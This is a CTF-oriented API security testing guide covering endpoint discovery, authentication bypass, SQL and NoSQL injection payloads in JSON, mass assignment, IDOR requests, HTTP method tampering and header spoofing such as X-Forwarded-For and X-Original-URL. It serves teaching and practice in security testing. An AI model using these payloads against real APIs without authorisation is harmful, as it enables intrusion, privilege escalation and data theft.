# API Security Testing Guide

## Overview
REST and JSON APIs are common CTF targets. They often have weaker security than traditional web forms because developers assume they're "hidden" from users.

## Attack Strategy

### Step 1: API Discovery
- Check /api, /api/v1, /api/v2, /rest, /graphql
- Read JavaScript files for fetch(), axios, XMLHttpRequest calls
- Check api_endpoints_from_js in page analysis
- Try /swagger, /swagger-ui, /api-docs, /openapi.json
- Check robots.txt and sitemap.xml for API paths

### Step 2: Authentication Bypass
```
# No auth check
GET /api/admin/users

# JWT manipulation
Authorization: Bearer <forged_token>

# API key guessing
X-API-Key: admin
X-API-Key: test
X-API-Key: 1234

# Parameter-based auth bypass
GET /api/users?admin=true
```

### Step 3: Injection in JSON APIs
```json
// SQL injection in JSON values
{"username": "admin' OR 1=1--", "password": "x"}

// NoSQL injection
{"username": "admin", "password": {"$ne": ""}}
{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}

// Object injection / mass assignment
{"username": "user", "password": "pass", "role": "admin", "isAdmin": true}
```

### Step 4: IDOR via API
```
# Direct object reference
GET /api/users/1
GET /api/orders/1
GET /api/files/1

# Parameter manipulation
GET /api/user?id=1
GET /api/profile?user_id=admin
```

### Step 5: Method Tampering
```
# Change GET to PUT/PATCH/DELETE
PUT /api/users/1 {"role": "admin"}
PATCH /api/settings {"debug": true}
DELETE /api/users/2
```

### Step 6: Content-Type Confusion
- Try application/json when form-data expected (and vice versa)
- Try application/xml for XXE
- Try text/plain to bypass CORS preflight

## Common API Endpoints in CTFs
```
/api/login          - Authentication
/api/register       - User creation (try mass assignment)
/api/users          - User listing (IDOR)
/api/admin          - Admin panel (auth bypass)
/api/flag           - Direct flag access
/api/upload         - File upload
/api/execute        - Command execution
/api/search?q=      - SQL/NoSQL injection point
/api/export?file=   - LFI/path traversal
```

## Key Headers
```
Content-Type: application/json
Authorization: Bearer <token>
X-Forwarded-For: 127.0.0.1
X-Original-URL: /admin
X-Custom-IP-Authorization: 127.0.0.1
```
